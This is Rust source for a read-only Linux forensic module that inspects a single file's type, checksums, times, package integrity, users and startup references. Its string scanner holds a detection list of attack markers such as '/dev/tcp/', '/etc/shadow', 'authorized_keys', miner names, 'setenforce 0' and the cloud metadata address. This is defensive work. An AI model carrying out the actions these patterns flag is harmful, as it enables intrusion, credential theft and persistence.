// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Everything about one file, for the question "what is this, and should it be here?": what it really is
//! (by its first bytes, not its name), its checksums, all four times and what they contradict, who may
//! do what with it, the package it belongs to and whether it still is as installed, which processes run
//! or have it open, what starts it, and what is inside: a program's libraries and packed parts, a
//! script's signs, addresses and commands in its text.
//!
//! It only reads, and as root it leaves the access times of the files it reads as they are, wherever the
//! file system knows O_NOATIME; that a directory was listed shows. So the package manager isn't asked to
//! verify a package, which reads every file of it: its database says what the checksum should be. A
//! finding is a reason to look, with the technique it fits; what is ordinary is said to be ordinary.

use std::collections::{BTreeSet, HashMap};
use std::io::Read;
use std::os::unix::ffi::OsStrExt;
use std::os::unix::fs::{FileTypeExt, MetadataExt};
use std::path::{Path, PathBuf};

use serde::Serialize;

use super::elf::{self, Elf};
use super::hash::{self, Sums};
use super::indicators::{follow, homes, told};
use super::timeline::{stamp, stat_of, Stat};
use crate::distro::Family;
use crate::fsys::Root;
use crate::security::Ctx;
use crate::sys::pkgverify::aliases;
use crate::sys::preload::Level;
use crate::util::{fmt_bytes, sanitize};

/// The most of a file that is hashed.
const HASH_MAX: u64 = 4 << 30;
/// The most of a file whose inside is looked at.
const INSIDE_MAX: usize = 64 << 20;

/// Something worth saying about it.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Note {
    pub level: Level,
    pub what: String,
    /// What follows, and the technique.
    pub why: String,
}

/// The facts.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Facts {
    pub path: String,
    /// What it is by its content.
    pub kind: String,
    pub size: u64,
    pub sums: Option<Sums>,
    /// (which time, local time, seconds).
    pub times: Vec<(String, String, i64)>,
    /// Mode, owner, ACL, capabilities, security label, attributes: (name, value).
    pub rights: Vec<(String, String)>,
    /// The package that installed it, and whether it is as installed.
    pub package: String,
    /// Processes that run it or have it open: (PID, name, how).
    pub used_by: Vec<(i32, String, String)>,
    /// Where it is named so that it starts: (file, line).
    pub started_by: Vec<(String, String)>,
    pub elf: Option<Elf>,
    /// Telling strings from inside: (what kind, the string).
    pub inside: Vec<(String, String)>,
    /// What stands out, worst first.
    pub notes: Vec<Note>,
}

/// What the first bytes say a file is, and whether the name says otherwise.
pub fn magic(b: &[u8]) -> &'static str {
    const M: &[(usize, &[u8], &str)] = &[
        (0, b"\x7fELF", "ELF program or library"),
        (0, b"#!", "script"),
        (0, b"\x1f\x8b", "gzip archive"),
        (0, b"BZh", "bzip2 archive"),
        (0, b"\xfd7zXZ\0", "xz archive"),
        (0, b"\x28\xb5\x2f\xfd", "zstd archive"),
        (0, b"PK\x03\x04", "zip archive (also jar, docx, apk)"),
        (0, b"7z\xbc\xaf\x27\x1c", "7-Zip archive"),
        (0, b"Rar!\x1a\x07", "RAR archive"),
        (257, b"ustar", "tar archive"),
        (0, b"!<arch>\n", "ar archive (a .deb or a static library)"),
        (0, b"\xed\xab\xee\xdb", "RPM package"),
        (0, b"%PDF-", "PDF document"),
        (0, b"\x89PNG\r\n", "PNG image"),
        (0, b"\xff\xd8\xff", "JPEG image"),
        (0, b"GIF8", "GIF image"),
        (0, b"SQLite format 3\0", "SQLite database"),
        (0, b"MZ", "Windows program (PE)"),
        (0, b"\xca\xfe\xba\xbe", "Java class or macOS program"),
        (0, b"-----BEGIN ", "PEM text (a key or a certificate)"),
        (0, b"\xd4\xc3\xb2\xa1", "packet capture"),
        (0, b"\x0a\x0d\x0d\x0a", "packet capture (pcapng)"),
        (0, b"LUKS\xba\xbe", "LUKS encrypted volume"),
        (0, b"\0asm", "WebAssembly"),
        (0, b"LPKSHHRH", "systemd journal"),
    ];
    if b.is_empty() {
        return "empty";
    }
    if let Some((.., what)) = M.iter().find(|(o, m, _)| b.get(*o..o + m.len()) == Some(*m)) {
        return what;
    }
    let head = &b[..b.len().min(4096)];
    if head.contains(&0) || head.iter().filter(|c| **c < 9 || (14..32).contains(*c) && **c != 27).count() * 20 > head.len() { "data" } else { "text" }
}

/// The telling strings in a program or a script: addresses, commands and names that say what it is for,
/// each once. Plain substrings: a reader judges them, not the panel.
pub fn telling(b: &[u8]) -> Vec<(String, String)> {
    // (part of a string, what it says)
    const WORDS: &[(&str, &str)] = &[
        ("/etc/ld.so.preload", "names the file that loads a library into every program (T1574.006)"),
        ("LD_PRELOAD", "names the variable that loads a library first (T1574.006)"),
        ("authorized_keys", "names the file of allowed SSH keys (T1098.004)"),
        ("/etc/shadow", "names the password file (T1003.008)"),
        ("stratum+tcp", "speaks a mining pool's protocol (T1496.001)"),
        ("xmrig", "names a miner (T1496.001)"),
        ("/dev/tcp/", "opens a connection from a shell (T1059.004)"),
        ("HISTFILE", "touches the shell history (T1070.003)"),
        ("/var/log/wtmp", "names the login records (T1070.002)"),
        ("/var/log/lastlog", "names the login records (T1070.002)"),
        ("memfd_create", "can run a program that is never a file (T1620)"),
        ("init_module", "can load a kernel module (T1547.006)"),
        ("/proc/self/exe", "reads or restarts itself"),
        ("process_vm_writev", "can write into other processes (T1055)"),
        ("PTRACE", "can control other processes (T1055.008)"),
        ("crontab", "touches scheduled jobs (T1053.003)"),
        ("/etc/cron", "touches scheduled jobs (T1053.003)"),
        ("systemctl enable", "makes something start at boot (T1543.002)"),
        ("chattr +i", "makes files unchangeable (T1222.002)"),
        ("iptables -F", "empties the firewall (T1685)"),
        ("setenforce 0", "switches SELinux off (T1685)"),
        ("docker.sock", "talks to Docker, which is root on the machine (T1611)"),
        ("169.254.169.254", "asks the cloud's metadata service, which hands out credentials (T1552.005)"),
        (".onion", "an address in the Tor network (T1090.003)"),
        ("base64 -d", "decodes text (T1140)"),
    ];
    let mut out: Vec<(String, String)> = Vec::new();
    let mut seen = BTreeSet::new();
    let printable = |c: &u8| (32..127).contains(c);
    let mut i = 0;
    while i < b.len() && out.len() < 200 {
        if !printable(&b[i]) {
            i += 1;
            continue;
        }
        let n = b[i..].iter().take(2000).take_while(|c| printable(c)).count();
        // SAFETY of the text: printable ASCII only
        let s = std::str::from_utf8(&b[i..i + n]).unwrap_or("");
        i += n;
        if n < 5 {
            continue;
        }
        let shown = |s: &str| crate::util::ellipsize(s.trim(), 140);
        for (w, why) in WORDS {
            if s.contains(w) && seen.insert(w.to_string()) {
                // what stands around the word, not the whole of a linker's merged strings
                let at = s.find(w).unwrap_or(0);
                out.push((why.to_string(), shown(s.get(at.saturating_sub(30)..).unwrap_or(s))));
            }
        }
        for p in ["http://", "https://", "ftp://", "tcp://", "ws://", "wss://"] {
            for (at, _) in s.match_indices(p) {
                let u: String = s[at..].chars().take_while(|c| !c.is_whitespace() && !"\"'<>\\^`{}|".contains(*c)).take(140).collect();
                let host = u[p.len()..].split(['/', ':', '?']).next().unwrap_or("");
                if host.contains('.') && seen.insert(host.to_string()) {
                    out.push(("an address".into(), u));
                }
            }
        }
        for w in s.split(|c: char| !(c.is_ascii_digit() || c == '.' || c == ':')) {
            let ip = w.split(':').next().unwrap_or("");
            if ip.split('.').count() == 4 && ip.parse::<std::net::Ipv4Addr>().is_ok_and(|a| !a.is_unspecified() && !a.is_loopback() && !a.is_broadcast() && a.octets()[0] > 3) && seen.insert(ip.to_string()) {
                out.push(("an IP address (or a version number)".into(), w.trim_matches(':').to_string()));
            }
        }
    }
    out
}

/// What the times say together.
pub fn time_notes(s: &Stat, now: i64, packaged: bool, nanos: (i64, i64)) -> Vec<Note> {
    let mut v = Vec::new();
    let mut add = |level, what: String, why: &str| v.push(Note { level, what, why: why.to_string() });
    if s.mtime > now + 60 {
        add(Level::Review, format!("its content is dated {}, which is in the future", stamp(s.mtime)), "the time was set by hand, or the clock was wrong (T1070.006)");
    }
    if s.btime > 0 && s.btime > s.mtime + 86_400 && !packaged {
        add(Level::Review, format!("the file appeared here on {}, with content dated {}", stamp(s.btime), stamp(s.mtime)), "it was copied or unpacked with its old date, or its date was set back to look old (T1070.006)");
    }
    if nanos.0 == 0 && nanos.1 != 0 && s.ctime > s.mtime && !packaged {
        add(Level::Info, "its modification time has no fraction of a second".into(), "written by a program that sets times (tar, rsync, touch -d), not by saving the file");
    }
    if s.ctime > s.mtime + 86_400 && s.btime < s.ctime - 60 {
        add(Level::Info, format!("its mode, owner, name or times changed on {}, long after its content", stamp(s.ctime)), "ordinary for a file that was moved, or whose rights were changed; the change time can't be set by hand");
    }
    v
}

/// The immutable and append-only flags, where the file system has them (FS_IOC_GETFLAGS).
pub(crate) fn attributes(f: &std::fs::File) -> Option<(bool, bool)> {
    use std::os::fd::AsRawFd;
    let mut flags: libc::c_long = 0;
    // SAFETY: an open file, and a long for the answer, as FS_IOC_GETFLAGS asks.
    let r = unsafe { libc::ioctl(f.as_raw_fd(), libc::FS_IOC_GETFLAGS, &mut flags) };
    (r == 0).then_some((flags & 0x10 != 0, flags & 0x20 != 0))
}

/// Who runs the file, or has it open or mapped: by its device and inode, so another name for it counts and
/// a new file under the old name doesn't.
fn users_of(dev: u64, ino: u64) -> Vec<(i32, String, String)> {
    let same = |p: &str| std::fs::metadata(p).is_ok_and(|m| m.dev() == dev && m.ino() == ino);
    let mut out = Vec::new();
    for pid in crate::sys::proc::pids() {
        let mut how: Vec<&str> = Vec::new();
        if same(&format!("/proc/{pid}/exe")) {
            how.push("runs it");
        }
        // the device in maps is printed as hexadecimal major:minor
        let (maj, min) = (libc::major(dev), libc::minor(dev));
        if how.is_empty() && crate::sys::proc::text(format!("/proc/{pid}/maps")).unwrap_or_default().lines().any(|l| { let mut w = l.split_whitespace().skip(3); w.next().and_then(|d| d.split_once(':')).is_some_and(|(a, b)| u32::from_str_radix(a, 16) == Ok(maj) && u32::from_str_radix(b, 16) == Ok(min)) && w.next().and_then(|i| i.parse().ok()) == Some(ino) }) {
            how.push("has it in memory");
        }
        if std::fs::read_dir(format!("/proc/{pid}/fd")).into_iter().flatten().flatten().any(|e| same(&e.path().to_string_lossy())) {
            how.push("has it open");
        }
        if !how.is_empty() && pid != std::process::id() as i32 {
            out.push((pid, sanitize(&crate::util::read_trim(&format!("/proc/{pid}/comm"))), how.join(", ")));
        }
    }
    out
}

/// The byte that \xNN at the start of `b` stands for in a name as [`plain_name`] writes it: only one that isn't
/// written as it is. So the names of systemd's units stay what they are, which have \x2d for a dash.
fn written_out(b: &[u8]) -> Option<u8> {
    let hex = b.get(..4)?.strip_prefix(b"\\x").filter(|h| h.iter().all(u8::is_ascii_hexdigit))?;
    u8::from_str_radix(std::str::from_utf8(hex).ok()?, 16).ok().filter(|b| *b < 32 || *b == b'\\' || *b > 126)
}

/// [`plain_name`], where the point is what is unusual about it: what can't be seen or told from a blank is written
/// out too, such as a space that doesn't break or one without a width.
fn spelled_out(name: &[u8]) -> String {
    let plain = plain_name(name);
    plain.chars().map(|c| if c.is_ascii() || c.is_alphanumeric() { c.to_string() } else { c.encode_utf8(&mut [0; 4]).bytes().map(|b| format!("\\x{b:02x}")).collect() }).collect()
}

/// A name as it is shown: a byte that is no letter in any language, and what a terminal would act on, as \xff,
/// so that two names that differ look different, and [`on_disk`] finds the file again.
pub(super) fn plain_name(name: &[u8]) -> String {
    let mut out = String::new();
    let hex = |out: &mut String, b: &[u8]| b.iter().for_each(|b| out.push_str(&format!("\\x{b:02x}")));
    for part in name.utf8_chunks() {
        let t = part.valid();
        if !t.contains("\\x") && sanitize(t) == t {
            out.push_str(t);
        } else {
            for (i, c) in t.char_indices() {
                let c = &t[i..i + c.len_utf8()];
                // (a \xff that the name really has gets its backslash written out)
                if sanitize(c) != c || written_out(&t.as_bytes()[i..]).is_some() { hex(&mut out, c.as_bytes()) } else { out.push_str(c) }
            }
        }
        hex(&mut out, part.invalid());
    }
    out
}

/// A path as it is shown: seen from the root, each name as [`plain_name`] writes it.
pub(super) fn shown(root: &Root, p: &Path) -> String {
    format!("/{}", plain_name(p.strip_prefix(&root.0).unwrap_or(p).as_os_str().as_bytes()))
}

/// The file a path means that is written as [`shown`] writes it; where there is none, the path as it stands.
pub(super) fn on_disk(root: &Root, path: &str) -> PathBuf {
    let (b, mut name, mut i) = (path.trim_start_matches('/').as_bytes(), Vec::new(), 0);
    while i < b.len() {
        let byte = written_out(&b[i..]);
        name.push(byte.unwrap_or(b[i]));
        i += if byte.is_some() { 4 } else { 1 };
    }
    let p = root.0.join(std::ffi::OsStr::from_bytes(&name));
    if std::fs::symlink_metadata(&p).is_ok() { p } else { root.p(path) }
}

/// PATH with the links on the way to it followed; the last name stays, as a link can be what is examined.
fn resolved(root: &Root, path: &str) -> String {
    let (dir, name) = path.rsplit_once('/').unwrap_or(("", path));
    let real = |p: &str| std::fs::canonicalize(root.p(p)).ok();
    match (real(dir), real("/")) {
        (Some(d), Some(r)) => format!("{}/{name}", d.strip_prefix(r).map_or(String::new(), |d| if d.as_os_str().is_empty() { String::new() } else { format!("/{}", d.to_string_lossy()) })),
        _ => path.to_string(),
    }
}

/// The names a file goes by in a package's list, a job or a start-up entry: the one given, the one with
/// the links on the way followed, and both with or without /usr, where that is the same directory.
pub(super) fn names_of(root: &Root, path: &str) -> Vec<String> {
    let at = resolved(root, path);
    let mut v = vec![path.to_string()];
    for n in [at.clone()].into_iter().chain(aliases(path)).chain(aliases(&at)) {
        if !v.contains(&n) && resolved(root, &n) == at {
            v.push(n);
        }
    }
    v
}

/// What is in a directory, sorted, up to `most` entries of it.
fn inside(dir: &Path, most: usize) -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = std::fs::read_dir(dir).into_iter().flatten().flatten().take(most).map(|e| e.path()).collect();
    v.sort();
    v
}

/// The start of a start-up file, 16 MiB as [`Root::read_start`] reads, with its access time left as it is.
/// A link is followed, as whatever starts it does, though not for longer than any real one takes; not to what
/// the kernel makes up, where reading can take something away (/proc/kmsg).
fn start_of(p: &Path) -> std::io::Result<Vec<u8>> {
    let real = follow("/".into(), p)?;
    if real.starts_with("/proc") || real.starts_with("/sys") {
        return Ok(Vec::new());
    }
    let mut b = Vec::new();
    hash::open_quietly(&real)?.take(16 << 20).read_to_end(&mut b)?;
    Ok(b)
}

/// The most start-up files of one home that are read, and the most bytes: its owner chooses how many there
/// are and how large.
const HOME_FILES: usize = 2000;
const HOME_BYTES: usize = 256 << 20;

/// The files that start things, or let somebody in, where one of these names of a file stands: (file,
/// line, the passwords in it left out); and the homes that have more of them than are read.
fn starters(ctx: &Ctx, names: &[String]) -> (Vec<(String, String)>, Vec<String>) {
    let root = &ctx.root;
    let mut files: Vec<PathBuf> = ["/etc/crontab", "/etc/anacrontab", "/etc/rc.local", "/etc/rc.d/rc.local", "/etc/profile", "/etc/bash.bashrc", "/etc/bashrc", "/etc/environment", "/etc/ld.so.preload", "/etc/sudoers", "/etc/inittab"].map(|f| root.p(f)).to_vec();
    // drop-in directories hold the ExecStart that counts
    let with_drop_ins = |dir: &Path, most: usize| -> Vec<PathBuf> { inside(dir, most).into_iter().flat_map(|p| if p.as_os_str().as_bytes().ends_with(b".d") { inside(&p, most) } else { vec![p] }).take(most).collect() };
    for d in [
        "/etc/systemd/system", "/usr/lib/systemd/system", "/run/systemd/system", "/etc/systemd/user", "/usr/lib/systemd/user", "/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/var/spool/cron", "/var/spool/cron/crontabs", "/etc/profile.d",
        "/etc/udev/rules.d", "/etc/xdg/autostart", "/etc/sudoers.d", "/etc/pam.d", "/etc/init.d", "/etc/modprobe.d", "/etc/logrotate.d", "/etc/update-motd.d", "/etc/NetworkManager/dispatcher.d", "/etc/apt/apt.conf.d", "/etc/polkit-1/rules.d",
    ] {
        files.extend(with_drop_ins(&root.p(d), usize::MAX));
    }
    let own: Vec<PathBuf> = names.iter().map(|n| root.p(n)).collect();
    let mut out = Vec::new();
    // the bytes of one file, 0 when it can't be read; None when its link is too long to follow
    let mut look = |f: &Path| {
        if own.iter().any(|p| p == f) {
            out.push((shown(root, f), "the file itself is in a place whose files are started".into()));
            return Some(0);
        }
        let b = match start_of(f) {
            Ok(b) => b,
            Err(e) => return (e.raw_os_error() != Some(libc::ELOOP)).then_some(0),
        };
        for (i, l) in String::from_utf8_lossy(&b).lines().enumerate() {
            let l = l.trim();
            // the whole path, not the start of a longer one
            let named = |path: &str| l.match_indices(path).any(|(at, _)| !l[at + path.len()..].starts_with(|c: char| c.is_alphanumeric() || "._-/".contains(c)) && !l[..at].ends_with(|c: char| c.is_alphanumeric() || "._/".contains(c)));
            if out.len() < 40 && !l.starts_with('#') && names.iter().any(|n| named(n)) {
                out.push((format!("{}:{}", shown(root, f), i + 1), sanitize(&crate::util::ellipsize(&told(l, false), 200))));
            }
        }
        Some(b.len())
    };
    files.iter().for_each(|f| {
        look(f);
    });
    let mut more = Vec::new();
    for h in homes(root) {
        let mut files: Vec<PathBuf> = [".bashrc", ".bash_profile", ".profile", ".bash_login", ".zshrc", ".zshenv", ".ssh/rc", ".ssh/authorized_keys", ".bash_logout"].iter().map(|f| h.join(f)).collect();
        for d in [".config/systemd/user", ".config/autostart"] {
            files.extend(with_drop_ins(&h.join(d), HOME_FILES + 1));
        }
        let (mut left, mut cut) = (HOME_BYTES, false);
        for (i, f) in files.iter().enumerate() {
            if left == 0 || i >= 2 * HOME_FILES {
                cut = true;
                break;
            }
            let n = look(f);
            cut |= n.is_none();
            left = left.saturating_sub(n.unwrap_or(0));
        }
        if cut {
            more.push(shown(root, &h));
        }
    }
    (out, more)
}

/// What the package manager has on record about a file.
#[derive(Debug, Default, PartialEq)]
struct Record {
    pkg: String,
    /// The checksum it was installed with, in hex. None for a link and a directory, and for what the
    /// package manager doesn't note.
    sum: Option<String>,
    /// One of the package's configuration files, which are there to be changed.
    config: bool,
    /// What differs besides the content: its mode, its owner, where a link leads.
    differs: Vec<&'static str>,
    /// The mode it was installed with, where that is on record.
    mode: Option<u32>,
}

/// The package a file belongs to and what is changed about it: (what to show, it is packaged, what to note).
fn package(ctx: &Ctx, names: &[String], sums: Option<&Sums>) -> (String, bool, Vec<Note>) {
    // by its length, the recorded checksum says which one it is
    let same = |sum: &str| sums.and_then(|s| match sum.len() { 32 => Some(s.md5 == sum), 40 => Some(s.sha1 == sum), 64 => Some(s.sha256 == sum), _ => None });
    let mut notes = Vec::new();
    let r = match ctx.family {
        Family::Debian => by_dpkg(ctx, names, sums.is_some(), &same, &mut notes),
        Family::Rhel => by_rpm(ctx, names, &same),
        Family::Arch => by_pacman(ctx, names),
        Family::Other => Err("this distribution's packages can't be asked".into()),
    };
    let r = match r {
        Ok(Some(r)) => r,
        Ok(None) => return ("none: no package installed it".into(), false, notes),
        Err(e) => return (format!("unknown: {e}"), false, notes),
    };
    let pkg = sanitize(&r.pkg);
    let content = r.sum.as_deref().and_then(same);
    let state = match content {
        Some(false) if r.config => "; a configuration file, changed since",
        Some(false) => {
            notes.push(Note { level: Level::Alert, what: format!("its content isn't what the package {pkg} installed"), why: "a program or library that isn't what its package installed was replaced or patched (T1554)".into() });
            "; its content differs from the package's"
        }
        Some(true) => "; its content is as installed",
        None if sums.is_some() => "; there is nothing on record to compare its content with",
        None => "",
    };
    // who may do what with it, or where it leads, isn't as the package left it
    let rights: Vec<&str> = r.differs.iter().copied().filter(|d| matches!(*d, "mode" | "owner" | "group" | "link" | "capabilities")).collect();
    let mode = std::fs::symlink_metadata(on_disk(&ctx.root, &names[0])).map_or(0, |m| m.mode());
    let (now, kind) = (mode & 0o7777, mode & libc::S_IFMT);
    if !rights.is_empty() {
        let was = r.mode.filter(|m| rights.contains(&"mode") && *m != now).map_or(String::new(), |m| format!(" (its mode was {m:04o}, and is {now:04o})"));
        // (configuration files are there to be changed, and setgid on a directory hands its group on to new files:
        // systemd sets it on /var/log/journal, and administrators on what a group shares)
        let shared = kind == libc::S_IFDIR && rights == ["mode"] && r.mode.is_some_and(|m| m ^ now == 0o2000);
        notes.push(Note { level: if r.config || shared { Level::Info } else { Level::Review }, what: format!("its {} {} as the package {pkg} installed it{was}", rights.join(" and "), if rights.len() > 1 { "aren't" } else { "isn't" }), why: "changed since, by an administrator or by somebody who wanted a way back (T1222.002)".into() });
    }
    // (only a file that can be run gives anybody rights by it)
    if kind == libc::S_IFREG && now & 0o111 != 0 && r.mode.is_some_and(|m| now & !m & 0o6000 != 0) {
        notes.push(Note { level: Level::Alert, what: format!("the package {pkg} didn't install it setuid or setgid, and it is"), why: "whoever runs it gets its owner's or its group's rights: a common way to come back as root (T1548.001)".into() });
    }
    // another content has another size and time as well
    let more: Vec<&str> = r.differs.into_iter().filter(|d| content != Some(false) || !matches!(*d, "size" | "modification time")).collect();
    let differs = if more.is_empty() { String::new() } else { format!("; not as the package has it: {}", more.join(", ")) };
    let unknown = if ctx.family == Family::Debian && content.is_some() { " (dpkg has no record of modes and owners)" } else { "" };
    (format!("{pkg}{state}{differs}{unknown}"), true, notes)
}

/// dpkg's record. It lists files under the names their packages were built with, so every name is asked
/// for. Where a diversion is in place (dpkg-divert(1)), the file under the name isn't the one of the
/// package that lists it: that one is where the diversion says. Only a file with `content` has a checksum
/// to look for.
fn by_dpkg(ctx: &Ctx, names: &[String], content: bool, same: &dyn Fn(&str) -> Option<bool>, notes: &mut Vec<Note>) -> Result<Option<Record>, String> {
    // -S takes a pattern: the characters that make one stand for themselves
    let ask = |names: &[String]| -> Result<(Vec<String>, Vec<Diversion>), String> {
        let asked: Vec<String> = names.iter().map(|n| n.chars().flat_map(|c| "\\*?[".contains(c).then_some('\\').into_iter().chain([c])).collect()).collect();
        let o = ctx.cmd(&["dpkg", "-S", "--"].into_iter().chain(asked.iter().map(String::as_str)).collect::<Vec<_>>());
        // 1: one of the names, or all, are in no package
        if matches!(o.code, 0 | 1) { Ok(listed(&o.out, names)) } else { Err(format!("dpkg can't be asked: {}", o.reason())) }
    };
    let bare = |p: &str| p.split(':').next().unwrap_or("").to_string();
    let record = |pkgs: &[String], names: &[String]| {
        if !content {
            // a directory: many packages have the same
            let more = if pkgs.len() > 1 { format!(" and {} more", pkgs.len() - 1) } else { String::new() };
            return pkgs.first().map(|p| Record { pkg: bare(p) + &more, ..Default::default() });
        }
        let mut all = pkgs.iter().map(|p| recorded_by_dpkg(ctx, p, names));
        // several packages can list one file
        let first = all.next()?;
        if first.sum.is_some() { Some(first) } else { all.find(|r| r.sum.is_some()).or(Some(first)) }
    };
    let (mut pkgs, moved) = ask(names)?;
    if let Some(d) = moved.iter().find(|d| names.contains(&d.to)).filter(|_| pkgs.is_empty()) {
        // the package's own file, out of the way: it is on record under the name it had
        let old = names_of(&ctx.root, &d.from);
        let (pkgs, _) = ask(&old)?;
        let pkgs: Vec<String> = pkgs.into_iter().filter(|p| Some(bare(p)) != d.by).collect();
        notes.push(Note { level: Level::Info, what: format!("it is the package's {}, moved here by {}", sanitize(&d.from), d.whose()), why: "another file has its place; `dpkg-divert --list` shows them all".into() });
        return Ok(record(&pkgs, &old));
    }
    if let Some(d) = moved.iter().find(|d| names.contains(&d.from)) {
        let others: Vec<String> = pkgs.iter().filter(|p| Some(bare(p)) != d.by).cloned().collect();
        pkgs.retain(|p| Some(bare(p)) == d.by);
        let to = sanitize(&d.to);
        if pkgs.is_empty() {
            let own = record(&others, names);
            if own.as_ref().and_then(|r| r.sum.as_deref()).and_then(same) == Some(true) {
                notes.push(Note { level: Level::Info, what: format!("{} is noted for it, but the package's own file is still here", d.whose()), why: "the next version of the package goes to the other name".into() });
                return Ok(own);
            }
            let of = if others.is_empty() { "the package's own file".to_string() } else { format!("the file of {}", sanitize(&others.join(", "))) };
            notes.push(Note { level: Level::Review, what: format!("it stands in place of {of}, which is now {to} ({})", d.whose()), why: "administrators keep a program of their own this way, and intruders a replaced one that the package check doesn't see (T1554, T1036.005)".into() });
            return Ok(None);
        }
        if !others.is_empty() {
            notes.push(Note { level: Level::Info, what: format!("it stands in place of the file of {}, which is now {to} ({})", sanitize(&others.join(", ")), d.whose()), why: "ordinary where one package replaces a file of another".into() });
        }
    }
    Ok(record(&pkgs, names))
}

/// One diversion of dpkg's: whose it is (None: made here, by an administrator or somebody else who is
/// root), and the two names.
#[derive(Debug, PartialEq)]
struct Diversion {
    by: Option<String>,
    from: String,
    to: String,
}

impl Diversion {
    fn whose(&self) -> String {
        self.by.as_ref().map_or("a local diversion".into(), |p| format!("a diversion of the package {}", sanitize(p)))
    }
}

/// What `dpkg -S` says: the packages that list one of these names, and the diversions. "PKG, PKG: PATH",
/// and before it, for a diverted name, "diversion by PKG from: PATH" and "... to: PATH", or "local
/// diversion from: PATH" and "... to: PATH".
fn listed(out: &str, names: &[String]) -> (Vec<String>, Vec<Diversion>) {
    let (mut pkgs, mut moved): (Vec<String>, Vec<Diversion>) = (Vec::new(), Vec::new());
    for l in out.lines() {
        let theirs = l.strip_prefix("diversion by ").and_then(|r| r.split_once(' ')).map(|(p, r)| (Some(p.to_string()), r));
        if let Some((by, r)) = theirs.or_else(|| Some((None, l.strip_prefix("local diversion ")?))) {
            if let Some(from) = r.strip_prefix("from: ") {
                moved.push(Diversion { by, from: from.into(), to: String::new() });
            } else if let (Some(to), Some(d)) = (r.strip_prefix("to: "), moved.last_mut()) {
                d.to = to.into();
            }
        } else if let Some((p, _)) = l.split_once(": ").filter(|(_, f)| names.iter().any(|n| n == f)) {
            pkgs.extend(p.split(", ").map(str::to_string));
        }
    }
    (pkgs, moved)
}

/// The checksum dpkg noted for one of these names when it unpacked PKG ("libc6:amd64", "bash"): in the
/// package's md5sums, and for a configuration file among its conffiles.
fn recorded_by_dpkg(ctx: &Ctx, pkg: &str, names: &[String]) -> Record {
    let bare = pkg.split(':').next().unwrap_or("");
    let is_it = |f: &str| names.iter().any(|n| n.trim_start_matches('/') == f.trim_start_matches('/'));
    let sums = [pkg, bare].iter().find_map(|p| ctx.root.read_string(&format!("/var/lib/dpkg/info/{p}.md5sums"))).unwrap_or_default();
    let r = Record { pkg: bare.into(), ..Default::default() };
    if let Some((h, _)) = sums.lines().filter_map(|l| l.split_once("  ")).find(|(_, f)| is_it(f)) {
        return Record { sum: Some(h.into()), ..r };
    }
    // " /etc/bash.bashrc 3aa8b92d1dd6ddf4daaedc019662f1dc", and " obsolete" after some
    let o = ctx.cmd(&["dpkg-query", "-W", "-f=${Conffiles}\n", "--", pkg]);
    let conf = o.out.lines().filter_map(|l| l.trim().split_once(' ')).find(|(f, _)| is_it(f));
    Record { sum: conf.and_then(|(_, h)| h.split(' ').next()).map(str::to_string), config: conf.is_some(), ..r }
}

/// rpm's record: it finds a file by any of its names, and lists it under the one its package has.
fn by_rpm(ctx: &Ctx, names: &[String], same: &dyn Fn(&str) -> Option<bool>) -> Result<Option<Record>, String> {
    // (RPMFILE_CONFIG; RPMVERIFY_FILEDIGEST: not set where the package says that the content changes)
    const CONFIG: u32 = 1;
    const CONTENT: u32 = 1;
    let path = names[0].as_str();
    let o = ctx.cmd(&["rpm", "-qf", "--qf", "[%{=NAME}\t%{FILENAMES}\t%{FILEDIGESTS}\t%{FILEFLAGS}\t%{FILEVERIFYFLAGS}\t%{FILEMODES:octal}\n]", "--", path]);
    if !o.ok() {
        return if o.out.contains("is not owned by any package") || o.err.contains("is not owned by any package") { Ok(None) } else { Err(format!("rpm can't be asked: {}", o.reason())) };
    }
    let is_it = same_file(&ctx.root, names);
    let mut v: Vec<Record> = Vec::new();
    for l in o.out.lines() {
        let f: Vec<&str> = l.split('\t').collect();
        let [pkg, file, sum, flags, verify, mode] = f[..] else { continue };
        if is_it(file) {
            let set = |v: &str, bit: u32| v.parse::<u32>().is_ok_and(|v| v & bit != 0);
            v.push(Record { pkg: pkg.into(), sum: Some(sum.to_string()).filter(|s| !s.is_empty() && set(verify, CONTENT)), config: set(flags, CONFIG), differs: Vec::new(), mode: u32::from_str_radix(mode, 8).ok().map(|m| m & 0o7777) });
        }
    }
    // two packages can share a file (32 and 64 bits), and both list it
    let at = v.iter().position(|r| r.sum.as_deref().and_then(same) == Some(true)).unwrap_or(0);
    if v.is_empty() {
        return Ok(None);
    }
    // a directory is in as many packages as have files there
    let more = if v.len() > 1 && v.iter().all(|r| r.sum.is_none()) { format!(" and {} more", v.len() - 1) } else { String::new() };
    let mut r = v.swap_remove(at);
    r.pkg += &more;
    // the rest by rpm itself, without the content, for which it would read every file of the package
    let o = ctx.cmd(&["rpm", "-Vf", "--nofiledigest", "--nodeps", "--noscripts", "--", path]);
    r.differs = crate::sys::pkgverify::parse_verify(&o.out).into_iter().find(|(f, _)| is_it(f)).map_or(Vec::new(), |(_, w)| crate::report::process::rpm_flags(&w));
    Ok(Some(r))
}

/// Whether a name in a package's list is this file: one of its names, or one that leads to the same
/// directory in a way of its own (/usr/sbin on Fedora 42 and later).
fn same_file<'a>(root: &'a Root, names: &'a [String]) -> impl Fn(&str) -> bool + 'a {
    let at = resolved(root, &names[0]);
    move |f: &str| names.iter().any(|n| n == f) || f.rsplit('/').next() == at.rsplit('/').next() && resolved(root, f) == at
}

/// pacman's record: the list of the package's files that it keeps, packed, in its database (mtree(5)).
fn by_pacman(ctx: &Ctx, names: &[String]) -> Result<Option<Record>, String> {
    let o = ctx.cmd(&["pacman", "-Qqo", "--", &names[0]]);
    let Some(pkg) = o.out.lines().next().map(str::trim).filter(|p| o.ok() && !p.is_empty()) else {
        return if o.out.contains("No package owns") || o.err.contains("No package owns") { Ok(None) } else { Err(format!("pacman can't be asked: {}", o.reason())) };
    };
    let dir = format!("/var/lib/pacman/local/{}", ctx.cmd(&["pacman", "-Q", "--", pkg]).out.trim().replace(' ', "-"));
    let is_it = same_file(&ctx.root, names);
    let list = ctx.cmd(&["gzip", "-dc", "--", &format!("{dir}/mtree")]);
    let (kept, line) = in_mtree(&list.out, &is_it);
